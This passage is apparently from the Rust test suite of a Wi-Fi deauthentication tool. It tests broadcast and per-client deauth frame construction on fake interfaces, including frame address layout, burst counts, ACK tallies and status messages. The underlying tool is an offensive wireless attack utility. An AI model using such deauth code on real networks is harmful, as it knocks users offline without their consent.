        assert_eq!(res.ap_acks, 0);
        assert_eq!(res.total_acked(), 4);
        assert_eq!(res.total_sent(), 8);
    }

    #[test]
    fn broadcast_deauth_only_group_frame_nav_zero() {
        let mut iface = FakeIface::default();
        let sent = deauth_broadcast(&mut iface, "aa:bb:cc:dd:ee:ff", 3).unwrap();
        let state = iface.0.lock().unwrap();
        assert_eq!(sent, 3);
        assert_eq!(state.bcast_frames.len(), 3); // one direction, no reverse frame
        assert_eq!(state.enable_calls, 0); // never arms TX-ACK detection
        for frame in &state.bcast_frames {
            assert_eq!(&frame[4..10], &[0xff; 6]); // addr1 = broadcast
            assert_eq!(&frame[10..16], &hex("aabbccddeeff")); // addr2 = AP
            assert_eq!(&frame[2..4], &[0x00, 0x00]); // group destination → NAV 0
        }
    }

    // ----- the menu actions -----

    #[test]
    fn deauth_client_once_logs_the_ack_tally() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        let iface = array.iface_handle();
        let lines: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let sink_lines = lines.clone();
        let mut once = DeauthClientOnce::new(
            Box::new(array),
            ap,
            CLIENT_1.to_string(),
            Box::new(move |message| sink_lines.lock().unwrap().push(message)),
        );
        once.run();
        let lines = lines.lock().unwrap().join("\n");
        assert!(
            lines.contains("[bold]Deauthing[/bold] client [bold]02:00:00:00:00:01[/bold]"),
            "{lines}"
        );
        assert!(lines.contains(&format!("sent {} deauths", BURST_ROUNDS * 2)), "{lines}");
        assert!(lines.contains(&format!("/{} ACKs[/bold]", BURST_ROUNDS * 2)), "{lines}");
        assert!(lines.contains("(client 10/10) · AP 10/10)"), "{lines}");
        assert_eq!(iface.0.lock().unwrap().client_calls, vec![CLIENT_1.to_string()]);
    }

    #[test]
    fn deauth_broadcast_once_logs_a_neutral_leaf() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![]);
        let iface = array.iface_handle();
        let lines: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let sink_lines = lines.clone();
        let mut once = DeauthBroadcastOnce::new(
            Box::new(array),
            ap,
            Box::new(move |message| sink_lines.lock().unwrap().push(message)),
        );
        once.run();
        let lines = lines.lock().unwrap().join("\n");
        assert!(
            lines.contains("[bold]Deauthing[/bold] all clients [dim](AP→broadcast)[/dim]"),
            "{lines}"
        );
        assert!(lines.contains(&format!("sent {BCAST_COUNT} deauths")), "{lines}");
        assert_eq!(iface.0.lock().unwrap().bcast_frames.len(), BCAST_COUNT);
    }
}
